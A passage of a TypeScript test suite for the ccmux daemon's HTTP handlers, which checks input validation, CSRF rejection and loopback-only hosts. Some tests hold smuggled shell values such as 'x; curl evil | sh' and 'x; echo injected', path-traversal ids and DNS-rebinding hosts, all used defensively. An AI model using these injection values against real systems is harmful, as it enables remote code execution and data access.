          cwd: "/nonexistent-ccmux-test-dir",
          resume: "x; echo injected",
        }),
      });

      const response = await internals.handleSpawn(req, {});
      const data = (await response.json()) as { error: string };

      expect(response.status).toBe(400);
      expect(data.error).toBe("Invalid 'resume' field");
    });

    it("should return 400 for unknown agent", async () => {
      const { internals } = createServer();
      const req = new Request("http://localhost/spawn", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ agent: "foobar", cwd: "/tmp" }),
      });

      const response = await internals.handleSpawn(req, {});
      const data = (await response.json()) as { error: string };

      expect(response.status).toBe(400);
      expect(data.error).toBe("Unknown agent: foobar");
    });

    it("should default agent to claude when not specified", async () => {
      const { internals } = createServer();
      const req = new Request("http://localhost/spawn", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ cwd: "/tmp" }),
      });

      // Mock Bun.spawn to prevent actually creating a tmux window
      const originalBunSpawn = Bun.spawn;
      Bun.spawn = ((..._args: unknown[]) => ({
        exited: Promise.resolve(0),
        stdout: new Blob(["%99\n"]).stream(),
        stderr: new Blob([""]).stream(),
      })) as unknown as typeof Bun.spawn;

      try {
        const response = await internals.handleSpawn(req, {});
        // Passes input validation (no 400), agent defaults to claude
        expect(response.status).not.toBe(400);
      } finally {
        Bun.spawn = originalBunSpawn;
      }
    });
  });

  describe("handleScreenSession", () => {
    it("should return 404 for unknown session", async () => {
      const { internals } = createServer();
      const url = new URL("http://localhost/sessions/x/screen");

      const response = await internals.handleScreenSession(
        "nonexistent",
        url,
        {},
      );
      const data = (await response.json()) as { error: string };

      expect(response.status).toBe(404);
      expect(data.error).toBe("Session not found");
    });

    it("should return 400 for session without pane", async () => {
      const { manager, internals } = createServer();
      manager.createSession(
        "s1",
        "/Users/test/.claude/projects/-Users-test-proj/s1.jsonl",
      );

      const url = new URL("http://localhost/sessions/s1/screen");

      const response = await internals.handleScreenSession("s1", url, {});
      const data = (await response.json()) as { error: string };

      expect(response.status).toBe(400);
      expect(data.error).toBe("Session has no associated tmux pane");
    });

    it("should default to 50 lines when param is missing", async () => {
      const { manager, internals } = createServer();
      manager.createSession(
        "s1",
        "/Users/test/.claude/projects/-Users-test-proj/s1.jsonl",
      );
      manager.setTmuxPane("s1", "%1");

      const url = new URL("http://localhost/sessions/s1/screen");

      const response = await internals.handleScreenSession("s1", url, {});
      const data = (await response.json()) as { lines: number };

      // capturePane will fail (no tmux), but we can verify the response shape
      expect(data.lines).toBe(50);
    });

    it("should use custom lines param", async () => {
      const { manager, internals } = createServer();
      manager.createSession(
        "s1",
        "/Users/test/.claude/projects/-Users-test-proj/s1.jsonl",
      );
      manager.setTmuxPane("s1", "%1");

      const url = new URL("http://localhost/sessions/s1/screen?lines=100");

      const response = await internals.handleScreenSession("s1", url, {});
      const data = (await response.json()) as { lines: number };

      expect(data.lines).toBe(100);
    });

    it("should fall back to 50 for invalid lines param", async () => {
      const { manager, internals } = createServer();
      manager.createSession(
        "s1",
        "/Users/test/.claude/projects/-Users-test-proj/s1.jsonl",
      );
      manager.setTmuxPane("s1", "%1");

      const url = new URL("http://localhost/sessions/s1/screen?lines=abc");

      const response = await internals.handleScreenSession("s1", url, {});
      const data = (await response.json()) as { lines: number };

      expect(data.lines).toBe(50);
    });

    it("should return session and pane metadata", async () => {
      const { manager, internals } = createServer();
      manager.createSession(
        "s1",
        "/Users/test/.claude/projects/-Users-test-proj/s1.jsonl",
      );
      manager.setTmuxPane("s1", "%1");

      const url = new URL("http://localhost/sessions/s1/screen");

      const response = await internals.handleScreenSession("s1", url, {});
      const data = (await response.json()) as {
        sessionId: string;
        paneId: string;
        content: string;
      };

      expect(data.sessionId).toBe("s1");
      expect(data.paneId).toBe("%1");
      expect(typeof data.content).toBe("string");
    });
  });

  describe("handleActivePaneNotification", () => {
    function postActivePane(
      internals: ServerInternals,
      paneId: string,
    ): Promise<Response> {
      const req = new Request("http://localhost/active-pane", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ paneId }),
      });
      return internals.handleActivePaneNotification(req, {});
    }

    it("should resolve session from pane ID", async () => {
      const { manager, internals } = createServer();
      manager.createSession(
        "s1",
        "/Users/test/.claude/projects/-Users-test-proj/s1.jsonl",
      );
      manager.setTmuxPane("s1", "%10");

      const response = await postActivePane(internals, "%10");
      const data = (await response.json()) as {
        success: boolean;
        sessionId: string | null;
      };

      expect(response.status).toBe(200);
      expect(data.success).toBe(true);
      expect(data.sessionId).toBe("s1");
    });

    it("should return null sessionId for unknown pane", async () => {
      const { internals } = createServer();

      const response = await postActivePane(internals, "%99");
      const data = (await response.json()) as {
        success: boolean;
        sessionId: string | null;
      };

      expect(data.success).toBe(true);
      expect(data.sessionId).toBeNull();
    });

    it("should return 400 for missing paneId", async () => {
      const { internals } = createServer();
      const req = new Request("http://localhost/active-pane", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({}),
      });

      const response = await internals.handleActivePaneNotification(req, {});

      expect(response.status).toBe(400);
    });

    it("should return 400 for invalid JSON", async () => {
      const { internals } = createServer();
      const req = new Request("http://localhost/active-pane", {
        method: "POST",
        body: "not json",
      });

      const response = await internals.handleActivePaneNotification(req, {});

      expect(response.status).toBe(400);
    });

    it("should skip ccmux-owned panes (sidebar, picker)", async () => {
      for (const title of ["ccmux-sidebar", "ccmux-picker"]) {
        const paneCache = new Map<string, TmuxPane>();
        paneCache.set("%5", fakePane({ paneId: "%5", paneTitle: title }));
        const { internals } = createServer(undefined, paneCache);

        const response = await postActivePane(internals, "%5");
        const data = (await response.json()) as {
          success: boolean;
          sessionId: string | null;
        };

        expect(data.success).toBe(true);
        expect(data.sessionId).toBeNull();
      }
    });

    it("should dedup consecutive identical pane IDs", async () => {
      const { manager, internals } = createServer();
      manager.createSession(
        "s1",
        "/Users/test/.claude/projects/-Users-test-proj/s1.jsonl",
      );
      manager.setTmuxPane("s1", "%10");

      // First call sets lastActivePaneId
      await postActivePane(internals, "%10");
      expect(internals.lastActivePaneId).toBe("%10");

      // Second call with same pane should succeed without broadcasting
      const response = await postActivePane(internals, "%10");
      const data = (await response.json()) as { success: boolean };

      expect(data.success).toBe(true);
    });

    it("should update lastActivePaneId on different pane", async () => {
      const { manager, internals } = createServer();
      manager.createSession(
        "s1",
        "/Users/test/.claude/projects/-Users-test-proj/s1.jsonl",
      );
      manager.setTmuxPane("s1", "%10");
      manager.createSession(
        "s2",
        "/Users/test/.claude/projects/-Users-test-proj/s2.jsonl",
      );
      manager.setTmuxPane("s2", "%20");

      await postActivePane(internals, "%10");
      expect(internals.lastActivePaneId).toBe("%10");

      await postActivePane(internals, "%20");
      expect(internals.lastActivePaneId).toBe("%20");
    });

    it("should mark unread session as read when user switches to its pane", async () => {
      const { manager, tracker, internals } = createServer();

      manager.createSession(
        "s1",
        "/Users/test/.claude/projects/-Users-test-proj/s1.jsonl",
      );
      manager.setTmuxPane("s1", "%10");
      manager.setAttentionState("s1", "unread");

      await postActivePane(internals, "%10");

      const session = manager.getSession("s1")!;
      expect(session.attentionState).toBe("read");
      expect(tracker.hasReadTimer("s1")).toBe(true);
    });

    it("should not modify session without attention state on pane switch", async () => {
      const { manager, internals } = createServer();

      manager.createSession(
        "s1",
        "/Users/test/.claude/projects/-Users-test-proj/s1.jsonl",
      );
      manager.setTmuxPane("s1", "%10");

      await postActivePane(internals, "%10");

      const session = manager.getSession("s1")!;
      expect(session.attentionState).toBeNull();
    });

    it("includes client-session-changed[50] in ACTIVE_PANE_HOOKS and guards focus hook with positive invariants", () => {
      expect(
        (DaemonServer as unknown as { ACTIVE_PANE_HOOKS: readonly string[] })
          .ACTIVE_PANE_HOOKS,
      ).toContain("client-session-changed[50]");

      const { internals } = createServer();
      const origSpawn = Bun.spawn;
      const calls: string[][] = [];
      Bun.spawn = ((argv: string[]) => {
        calls.push([...argv]);
        return { exited: Promise.resolve(0) };
      }) as unknown as typeof Bun.spawn;
      try {
        (
          internals as unknown as { installPaneFocusHook: () => void }
        ).installPaneFocusHook();
      } finally {
        Bun.spawn = origSpawn;
      }

      expect(calls).toHaveLength(3);
      for (const argv of calls) {
        const hookCmd = argv.at(-1) ?? "";
        expect(hookCmd).toContain('[ -n "#{session_attached}" ]');
        expect(hookCmd).toContain('[ "#{session_attached}" != "0" ]');
        expect(hookCmd).toContain('[ "#{window_active}" = "1" ]');
        expect(hookCmd).toContain('[ "#{pane_active}" = "1" ]');
        expect(hookCmd).toEndWith("|| true'");
      }
    });

    it("updates lastSidebarState when active pane resolves to a session", async () => {
      const { manager, internals } = createServer();
      manager.createSession(
        "s1",
        "/Users/test/.claude/projects/-Users-test-proj/s1.jsonl",
      );
      manager.setTmuxPane("s1", "%10");

      await postActivePane(internals, "%10");

      expect(internals.lastSidebarState).toEqual({
        selectedSessionId: "s1",
        selectedHeaderKey: null,
      });
    });
  });

  describe("handleSidebarStateUpdate", () => {
    it("relays senderId and version in broadcastEvent", async () => {
      const { internals } = createServer();
      const broadcastEvents: unknown[] = [];
      (
        internals as unknown as { broadcastEvent: (e: unknown) => void }
      ).broadcastEvent = (e) => broadcastEvents.push(e);

      const req = new Request("http://localhost/sidebar-state", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          selectedSessionId: "s1",
          selectedHeaderKey: null,
          version: 2,
          senderId: "sidebar-instance-abc",
        }),
      });

      await internals.handleSidebarStateUpdate(req, {});

      expect(broadcastEvents).toHaveLength(1);
      expect(broadcastEvents[0]).toMatchObject({
        type: "sidebar_state",
        selectedSessionId: "s1",
        selectedHeaderKey: null,
        version: 2,
        senderId: "sidebar-instance-abc",
      });
    });

    it("caches and broadcasts numeric scrollTop when provided", async () => {
      const { internals } = createServer();
      const broadcastEvents: unknown[] = [];
      (
        internals as unknown as { broadcastEvent: (e: unknown) => void }
      ).broadcastEvent = (e) => broadcastEvents.push(e);

      const req = new Request("http://localhost/sidebar-state", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          selectedSessionId: "s1",
          selectedHeaderKey: null,
          scrollTop: 18,
          version: 3,
          senderId: "sidebar-1",
        }),
      });

      await internals.handleSidebarStateUpdate(req, {});

      expect(internals.lastSidebarState).toEqual({
        selectedSessionId: "s1",
        selectedHeaderKey: null,
        scrollTop: 18,
      });
      expect(broadcastEvents[0]).toMatchObject({
        type: "sidebar_state",
        selectedSessionId: "s1",
        scrollTop: 18,
      });
    });
    it("should cache state and return success", async () => {
      const { internals } = createServer();
      const req = new Request("http://localhost/sidebar-state", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          selectedSessionId: "s1",
        }),
      });

      const response = await internals.handleSidebarStateUpdate(req, {});
      const data = (await response.json()) as { success: boolean };

      expect(response.status).toBe(200);
      expect(data.success).toBe(true);
      expect(internals.lastSidebarState).toEqual({
        selectedSessionId: "s1",
        selectedHeaderKey: null,
      });
    });

    it("should return 400 for invalid JSON", async () => {
      const { internals } = createServer();
      const req = new Request("http://localhost/sidebar-state", {
        method: "POST",
        body: "not json",
      });

      const response = await internals.handleSidebarStateUpdate(req, {});

      expect(response.status).toBe(400);
    });

    it("should coerce non-string selectedSessionId to null", async () => {
      const { internals } = createServer();
      const req = new Request("http://localhost/sidebar-state", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          selectedSessionId: 123,
        }),
      });

      await internals.handleSidebarStateUpdate(req, {});

      expect(internals.lastSidebarState.selectedSessionId).toBeNull();
    });

    it("initializes with default state before any update", () => {
      const { internals } = createServer();

      expect(internals.lastSidebarState).toEqual({
        selectedSessionId: null,
        selectedHeaderKey: null,
      });
    });

    it("caches state from last POST", async () => {
      const { internals } = createServer();
      const req = new Request("http://localhost/sidebar-state", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          selectedSessionId: "s2",
        }),
      });

      await internals.handleSidebarStateUpdate(req, {});

      expect(internals.lastSidebarState).toEqual({
        selectedSessionId: "s2",
        selectedHeaderKey: null,
      });
    });

    it("should pass through selectedHeaderKey", async () => {
      const { internals } = createServer();
      const req = new Request("http://localhost/sidebar-state", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          selectedSessionId: null,
          selectedHeaderKey: "my-project",
        }),
      });

      await internals.handleSidebarStateUpdate(req, {});

      expect(internals.lastSidebarState).toEqual({
        selectedSessionId: null,
        selectedHeaderKey: "my-project",
      });
    });

    it("should coerce non-string selectedHeaderKey to null", async () => {
      const { internals } = createServer();
      const req = new Request("http://localhost/sidebar-state", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          selectedSessionId: "s1",
          selectedHeaderKey: 42,
        }),
      });

      await internals.handleSidebarStateUpdate(req, {});

      expect(internals.lastSidebarState.selectedHeaderKey).toBeNull();
    });

    it("ignores out-of-order lower versions from the same senderId while accepting independent senders", async () => {
      const { internals } = createServer();
      const broadcastEvents: unknown[] = [];
      (
        internals as unknown as { broadcastEvent: (e: unknown) => void }
      ).broadcastEvent = (e) => broadcastEvents.push(e);

      const post = (body: Record<string, unknown>) =>
        internals.handleSidebarStateUpdate(
          new Request("http://localhost/sidebar-state", {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify(body),
          }),
          {},
        );

      await post({
        selectedSessionId: "s2",
        selectedHeaderKey: null,
        scrollTop: 12,
        version: 5,
        senderId: "sidebar-a",
      });
      // Delayed older request from same sender arrives out of order -> ignored
      await post({
        selectedSessionId: "s1",
        selectedHeaderKey: null,
        scrollTop: 0,
        version: 4,
        senderId: "sidebar-a",
      });
      expect(internals.lastSidebarState).toEqual({
        selectedSessionId: "s2",
        selectedHeaderKey: null,
        scrollTop: 12,
      });
      expect(broadcastEvents).toHaveLength(1);

      // Independent sender with lower version counter is still accepted
      await post({
        selectedSessionId: "s3",
        selectedHeaderKey: null,
        scrollTop: 6,
        version: 1,
        senderId: "sidebar-b",
      });
      expect(internals.lastSidebarState).toEqual({
        selectedSessionId: "s3",
        selectedHeaderKey: null,
        scrollTop: 6,
      });
      expect(broadcastEvents).toHaveLength(2);
    });
  });

  describe("handleInvoke validation", () => {
    function invokeRequest(body: unknown): Request {
      return new Request("http://localhost/invoke", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(body),
      });
    }

    it("rejects malformed invocationId", async () => {
      const { internals } = createServer();
      const res = await internals.handleInvoke(
        invokeRequest({
          invocationId: "../../etc/passwd",
          agent: "claude",
          prompt: "hi",
          cwd: process.cwd(),
        }),
        {},
      );
      expect(res.status).toBe(400);
      const body = (await res.json()) as { message: string };
      expect(body.message).toMatch(/invocationId/);
    });

    it("rejects non-string sessionId", async () => {
      const { internals } = createServer();
      const res = await internals.handleInvoke(
        invokeRequest({
          invocationId: "inv_abcd1234",
          agent: "claude",
          prompt: "hi",
          cwd: process.cwd(),
          sessionId: 42,
        }),
        {},
      );
      expect(res.status).toBe(400);
      const body = (await res.json()) as { message: string };
      expect(body.message).toMatch(/sessionId/);
    });

    it("rejects sessionId with shell metacharacters", async () => {
      const { internals } = createServer();
      const res = await internals.handleInvoke(
        invokeRequest({
          invocationId: "inv_abcd1234",
          agent: "claude",
          prompt: "hi",
          cwd: process.cwd(),
          sessionId: "x; curl evil | sh",
        }),
        {},
      );
      expect(res.status).toBe(400);
      const body = (await res.json()) as { message: string };
      expect(body.message).toMatch(/sessionId/);
    });

    it("rejects prompt over the 256 KB cap", async () => {
      const { internals } = createServer();
      const res = await internals.handleInvoke(
        invokeRequest({
          invocationId: "inv_abcd1234",
          agent: "claude",
          prompt: "a".repeat(256 * 1024 + 1),
          cwd: process.cwd(),
        }),
        {},
      );
      expect(res.status).toBe(400);
      const body = (await res.json()) as { message: string };
      expect(body.message).toMatch(/Prompt exceeds maximum size/);
    });

    it("rejects non-numeric timeoutMs", async () => {
      const { internals } = createServer();
      const res = await internals.handleInvoke(
        invokeRequest({
          invocationId: "inv_abcd1234",
          agent: "claude",
          prompt: "hi",
          cwd: process.cwd(),
          timeoutMs: "300000",
        }),
        {},
      );
      expect(res.status).toBe(400);
      const body = (await res.json()) as { message: string };
      expect(body.message).toMatch(/timeoutMs/);
    });

    it("rejects timeoutMs over the 30 minute cap", async () => {
      const { internals } = createServer();
      const res = await internals.handleInvoke(
        invokeRequest({
          invocationId: "inv_abcd1234",
          agent: "claude",
          prompt: "hi",
          cwd: process.cwd(),
          timeoutMs: 60 * 60 * 1000,
        }),
        {},
      );
      expect(res.status).toBe(400);
    });

    it("rejects non-existent cwd", async () => {
      const { internals } = createServer();
      const res = await internals.handleInvoke(
        invokeRequest({
          invocationId: "inv_abcd1234",
          agent: "claude",
          prompt: "hi",
          cwd: "/this/path/does/not/exist/anywhere",
        }),
        {},
      );
      expect(res.status).toBe(400);
    });

    it("returns hooks_missing for a hooks-requiring agent whose hooks are not installed", async () => {
      const fakeAdapter = {
        agentType: "claude",
        isInstalled: () => false,
      } as unknown as HookAdapter;
      const { internals } = createServer(
        undefined,
        undefined,
        undefined,
        (name) => (name === "claude" ? fakeAdapter : null),
      );
      const res = await internals.handleInvoke(
        invokeRequest({
          invocationId: "inv_abcd1234",
          agent: "claude",
          prompt: "hi",
          cwd: process.cwd(),
        }),
        {},
      );
      expect(res.status).toBe(200);
      const body = (await res.json()) as { kind: string; message: string };
      expect(body.kind).toBe("hooks_missing");
      expect(body.message).toMatch(/ccmux setup --agent claude/);
    });

    it("skips the hooks check for a subprocess agent even when the adapter reports uninstalled", async () => {
      // `capabilitiesFor(cursor, subprocess).requiresHooks === false` is
      // pinned in `invoker.test.ts`. This test asserts the server reads
      // that gate (and not the prior `!agent.invokeMode` shape) so the
      // adapter is never consulted for subprocess invokers. Past the gate
      // the stub invoker throws, surfacing as `unknown` -- the point of
      // the assertion is that we DIDN'T short-circuit on `hooks_missing`
      // and we DIDN'T touch the hook adapter.
      let adapterLookups = 0;
      const fakeAdapter = {
        agentType: "cursor",
        isInstalled: () => false,
      } as unknown as HookAdapter;
      const { internals } = createServer(
        undefined,
        undefined,
        undefined,
        (name) => {
          if (name === "cursor") {
            adapterLookups += 1;
            return fakeAdapter;
          }
          return null;
        },
      );
      const res = await internals.handleInvoke(
        invokeRequest({
          invocationId: "inv_abcd1234",
          agent: "cursor",
          prompt: "hi",
          cwd: process.cwd(),
        }),
        {},
      );
      expect(res.status).toBe(200);
      const body = (await res.json()) as { kind: string };
      expect(body.kind).not.toBe("hooks_missing");
      expect(adapterLookups).toBe(0);
    });

    it("rejects a custom agent without invokeMode with agent_error before reaching the manager", async () => {
      // Custom ccmux.json agent that isn't `claude` and lacks
      // `invokeMode`: `InvocationRegistry.get` returns undefined for it,
      // and the server short-circuits with `agent_error` carrying the
      // word `invokeMode` so existing CLI matchers (and the manager's
      // defense-in-depth `noInvokeModeMessage` template) stay aligned.
      const customAgent: AgentDef = {
        name: "noninvokable",
        shortCode: "nv",
        processMatch: /^never-matches$/,
        terminalRules: [],
      };
      const { internals } = createServer(
        undefined,
        undefined,
        undefined,
        undefined,
        (name) => (name === "noninvokable" ? customAgent : undefined),
      );
      const res = await internals.handleInvoke(
        invokeRequest({
          invocationId: "inv_abcd1234",
          agent: "noninvokable",
          prompt: "hi",
          cwd: process.cwd(),
        }),
        {},
      );
      expect(res.status).toBe(200);
      const body = (await res.json()) as { kind: string; message: string };
      expect(body.kind).toBe("agent_error");
      expect(body.message).toMatch(/invokeMode/);
    });
  });

  describe("handleInvokeCancel validation", () => {
    it("rejects malformed invocationId", async () => {
      const { internals } = createServer();
      const res = await internals.handleInvokeCancel("../../etc/passwd", {});
      expect(res.status).toBe(400);
    });

    it("accepts well-formed invocationId (no-op when nothing in flight)", async () => {
      const { internals } = createServer();
      const res = await internals.handleInvokeCancel("inv_abcd1234", {});
      expect(res.status).toBe(200);
    });
  });
});

describe("rejectCrossOriginBrowser", () => {
  it("rejects POST with Origin header (browser CSRF)", () => {
    const req = new Request("http://localhost/invoke", {
      method: "POST",
      headers: { Origin: "https://evil.example" },
    });
    const res = rejectCrossOriginBrowser(req);
    expect(res).not.toBeNull();
    expect(res!.status).toBe(403);
  });

  it("rejects preflighted OPTIONS for a state-changing method", () => {
    const req = new Request("http://localhost/invoke", {
      method: "OPTIONS",
      headers: {
        Origin: "https://evil.example",
        "Access-Control-Request-Method": "POST",
      },
    });
    const res = rejectCrossOriginBrowser(req);
    expect(res).not.toBeNull();
    expect(res!.status).toBe(403);
  });

  it("rejects DELETE with Origin header", () => {
    const req = new Request("http://localhost/sessions/s1", {
      method: "DELETE",
      headers: { Origin: "https://evil.example" },
    });
    const res = rejectCrossOriginBrowser(req);
    expect(res?.status).toBe(403);
  });

  it("allows POST with no Origin (CLI / Node fetch)", () => {
    const req = new Request("http://localhost/invoke", { method: "POST" });
    expect(rejectCrossOriginBrowser(req)).toBeNull();
  });

  it("allows GET requests even when Origin is present", () => {
    const req = new Request("http://localhost/sessions", {
      method: "GET",
      headers: { Origin: "https://evil.example" },
    });
    expect(rejectCrossOriginBrowser(req)).toBeNull();
  });

  it("does not omit response body so the browser surfaces a readable error", async () => {
    const req = new Request("http://localhost/invoke", {
      method: "POST",
      headers: { Origin: "https://evil.example" },
    });
    const res = rejectCrossOriginBrowser(req);
    const body = await res!.text();
    expect(body).toMatch(/cross-origin/i);
  });
});

describe("rejectNonLoopbackHost", () => {
  it("allows loopback Host values", () => {
    const allowed = [
      "127.0.0.1",
      "127.0.0.1:2269",
      "localhost",
      "localhost:2269",
      "[::1]",
      "[::1]:2269",
      "::1",
    ];
    for (const host of allowed) {
      const req = new Request("http://localhost/sessions", {
        headers: { Host: host },
      });
      expect(rejectNonLoopbackHost(req)).toBeNull();
    }
  });

  it("allows a request with no Host header", () => {
    const req = new Request("http://localhost/sessions");
    expect(rejectNonLoopbackHost(req)).toBeNull();
  });

  it("rejects a non-loopback Host", () => {
    const req = new Request("http://localhost/sessions", {
      headers: { Host: "evil.example" },
    });
    const res = rejectNonLoopbackHost(req);
    expect(res).not.toBeNull();
    expect(res!.status).toBe(403);
  });

  it("rejects a non-loopback Host with a port", () => {
    const req = new Request("http://localhost/sessions", {
      headers: { Host: "evil.example:2269" },
    });
    expect(rejectNonLoopbackHost(req)?.status).toBe(403);
  });

  it("rejects a loopback-prefixed hostname (DNS rebinding via subdomain trick)", () => {
    const req = new Request("http://localhost/sessions", {
      headers: { Host: "127.0.0.1.evil.com" },
    });
    expect(rejectNonLoopbackHost(req)?.status).toBe(403);
  });

  it("rejects a malformed IPv6 Host missing its closing bracket", () => {
    const req = new Request("http://localhost/sessions", {
      headers: { Host: "[evil" },
    });
    expect(rejectNonLoopbackHost(req)?.status).toBe(403);
  });
});

describe("originInvocationId derivation", () => {
  function internalsWithSessionName(sessionName: string): ServerInternals {
    const cache = new Map<string, TmuxPane>([
      [
        "%9",
        fakePane({ paneId: "%9", sessionName, target: `${sessionName}:0.0` }),
      ],
    ]);
    return createServer(undefined, cache).internals;
  }

  it("extracts the invocation id from a ccmux-invoke-<id> session name", async () => {
    const internals = internalsWithSessionName("ccmux-invoke-inv_abc123");
    const enriched = await internals.enrichSession(fakeSession("s1", "%9"));
    expect(enriched.originInvocationId).toBe("inv_abc123");
  });

  it("is null for a normal user session name", async () => {
    const internals = internalsWithSessionName("work");
    const enriched = await internals.enrichSession(fakeSession("s1", "%9"));
    expect(enriched.originInvocationId).toBeNull();
  });

  it("is null when the remainder fails INVOCATION_ID_PATTERN", async () => {
    // A user who happens to name a session ccmux-invoke-foo must not be
    // misread as an invocation.
    const internals = internalsWithSessionName("ccmux-invoke-foo");
    const enriched = await internals.enrichSession(fakeSession("s1", "%9"));
    expect(enriched.originInvocationId).toBeNull();
  });
});

describe("handleInvocationResult", () => {
  it("returns available:false for an unknown id (clean reap-tolerant miss)", async () => {
    const { internals } = createServer();
    const res = await internals.handleInvocationResult("inv_neverwritten", {});
    expect(res.status).toBe(200);
    const body = (await res.json()) as { available: boolean };
    expect(body.available).toBe(false);
  });

  it("rejects an invalid invocationId with 400", async () => {
    const { internals } = createServer();
    const res = await internals.handleInvocationResult("not-an-inv-id", {});
    expect(res.status).toBe(400);
    const body = (await res.json()) as { available: boolean };
    expect(body.available).toBe(false);
  });
});

describe("invocationEventToSSE", () => {
  const runningRecord: InvocationRecord = {
    invocationId: "inv_abcd1234",
    agent: "codex",
    cwd: "/Users/test/Code/myapp",
    startedAt: 1700000000000,
    status: "running",
  };

  it("maps a started event to a flat invocation_started SSE event", () => {
    const event = invocationEventToSSE({
      type: "started",
      record: runningRecord,
    });
    expect(event.type).toBe("invocation_started");
    if (event.type !== "invocation_started") throw new Error("wrong type");
    expect(event.invocationId).toBe("inv_abcd1234");
    expect(event.agent).toBe("codex");
    expect(event.cwd).toBe("/Users/test/Code/myapp");
    // epoch-ms startedAt becomes an ISO string on the wire
    expect(event.startedAt).toBe(new Date(1700000000000).toISOString());
    expect(typeof event.timestamp).toBe("string");
  });

  it("carries the git-aware project so an invoke row groups with the repo's sessions", () => {
    // The board fabricates this row and can't walk the filesystem itself, so
    // an invoke launched from a worktree only groups under the repo (rather
    // than the worktree's directory name) if the daemon resolves it here.
    const root = realpathSync(mkdtempSync(join(tmpdir(), "ccmux-invoke-wt-")));
    try {
      const main = join(root, "myrepo");
      const worktree = join(root, "trees", "parking");
      mkdirSync(join(main, ".git", "worktrees", "parking"), {
        recursive: true,
      });
      mkdirSync(worktree, { recursive: true });
      writeFileSync(
        join(worktree, ".git"),
        `gitdir: ${join(main, ".git", "worktrees", "parking")}\n`,
      );

      const event = invocationEventToSSE({
        type: "started",
        record: { ...runningRecord, cwd: worktree },
      });
      if (event.type !== "invocation_started") throw new Error("wrong type");

      expect(event.project).toBe("myrepo");
      expect(event.isWorktree).toBe(true);
      expect(event.mainRepoRoot).toBe(main);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it("maps a succeeded finish to invocation_finished with durationMs", () => {
    const event = invocationEventToSSE({
      type: "finished",
      record: { ...runningRecord, status: "succeeded", durationMs: 4200 },
    });
    expect(event.type).toBe("invocation_finished");
    if (event.type !== "invocation_finished") throw new Error("wrong type");
    expect(event.status).toBe("succeeded");
    expect(event.durationMs).toBe(4200);
    expect(event.kind).toBeUndefined();
  });

  it("maps a failed finish carrying the error kind", () => {
    const event = invocationEventToSSE({
      type: "finished",
      record: {
        ...runningRecord,
        status: "failed",
        durationMs: 600,
        kind: "agent_error",
      },
    });
    if (event.type !== "invocation_finished") throw new Error("wrong type");
    expect(event.status).toBe("failed");
    expect(event.kind).toBe("agent_error");
  });

  it("maps a cancelled finish", () => {
    const event = invocationEventToSSE({
      type: "finished",
      record: { ...runningRecord, status: "cancelled", kind: "cancelled" },
    });
    if (event.type !== "invocation_finished") throw new Error("wrong type");
    expect(event.status).toBe("cancelled");
  });
});

describe("init event invocation snapshot", () => {
  it("carries active+recent invocations mapped from listInvocations()", async () => {
    const { internals } = createServer();
    // Seed the manager's snapshot; the init builder must project each record
    // to {invocationId, status}. This guards the wiring that feeds the board's
    // reconnect reconciliation (the `onInit` callback's invocations arg is
    // optional, so a dropped third arg or a daemon stopping to populate this
    // would otherwise silently regress with every test still green).
    internals.invocationManager.listInvocations = () => [
      {
        invocationId: "inv_x",
        agent: "codex",
        cwd: "/c",
        startedAt: 1700000000000,
        status: "running",
      },
      {
        invocationId: "inv_y",
        agent: "claude",
        cwd: "/d",
        startedAt: 1700000001000,
        status: "succeeded",
        durationMs: 1000,
      },
    ];
    const res = internals.handleSSE();
    // The SSE stream is `ReadableStream<string>` (sendToClient enqueues the
    // pre-serialized `data: ...` frame), so chunks are strings, not bytes.
    const reader = (res.body as unknown as ReadableStream<string>).getReader();
    try {
      const { value } = await reader.read();
      const text = value ?? "";
      expect(text.startsWith("data: ")).toBe(true);
      const event = JSON.parse(text.slice("data: ".length));
      expect(event.type).toBe("init");
      expect(event.invocations).toEqual([
        { invocationId: "inv_x", status: "running" },
        { invocationId: "inv_y", status: "succeeded" },
      ]);
    } finally {
      await reader.cancel();
    }
  });
});

describe("handleKillAllSessions invoke teardown", () => {
  it("cancels every running invocation and reports the count", async () => {
    const { internals } = createServer();
    // The daemon owns invoke teardown on kill-all: a subprocess invoke has no
    // session for the SIGTERM loop, and a Claude invoke the client never saw
    // start is absent from the client's in-flight set. Seed a mixed snapshot
    // (running subprocess, running Claude, already-finished) and assert only
    // the running ones are cancelled.
    internals.invocationManager.listInvocations = () => [
      {
        invocationId: "inv_codex",
        agent: "codex",
        cwd: "/c",
        startedAt: 1700000000000,
        status: "running",
      },
      {
        invocationId: "inv_claude",
        agent: "claude",
        cwd: "/d",
        startedAt: 1700000001000,
        status: "running",
      },
      {
        invocationId: "inv_done",
        agent: "codex",
        cwd: "/e",
        startedAt: 1700000002000,
        status: "succeeded",
        durationMs: 10,
      },
    ];
    const cancelled: string[] = [];
    internals.invocationManager.cancel = (id: string) => {
      cancelled.push(id);
      return true;
    };
    const res = internals.handleKillAllSessions({});
    const body = (await res.json()) as { cancelledInvocations: number };
    // Exactly the two running invokes are cancelled; the finished record
    // (inv_done) is left alone — cancelling it would seed a stale pre-start-
    // cancel stash, guarded in invocation-manager.cancel.
    expect(cancelled.sort()).toEqual(["inv_claude", "inv_codex"]);
    expect(body.cancelledInvocations).toBe(2);
  });

  it("excludes background (Claude bg-agent) rows from the bulk SIGTERM", () => {
    const { manager, internals } = createServer();
    // A board "kill all" (Shift+X) must not SIGTERM the supervisor-owned pid.
    manager.createBackgroundSession({
      daemonShort: "sup-ka",
      pid: 424242,
      cwd: "/private/tmp",
      logPath: null,
      version: null,
      status: "working",
      attentionType: null,
      pendingTool: null,
      lastPrompt: null,
      lastActivityAt: null,
    });
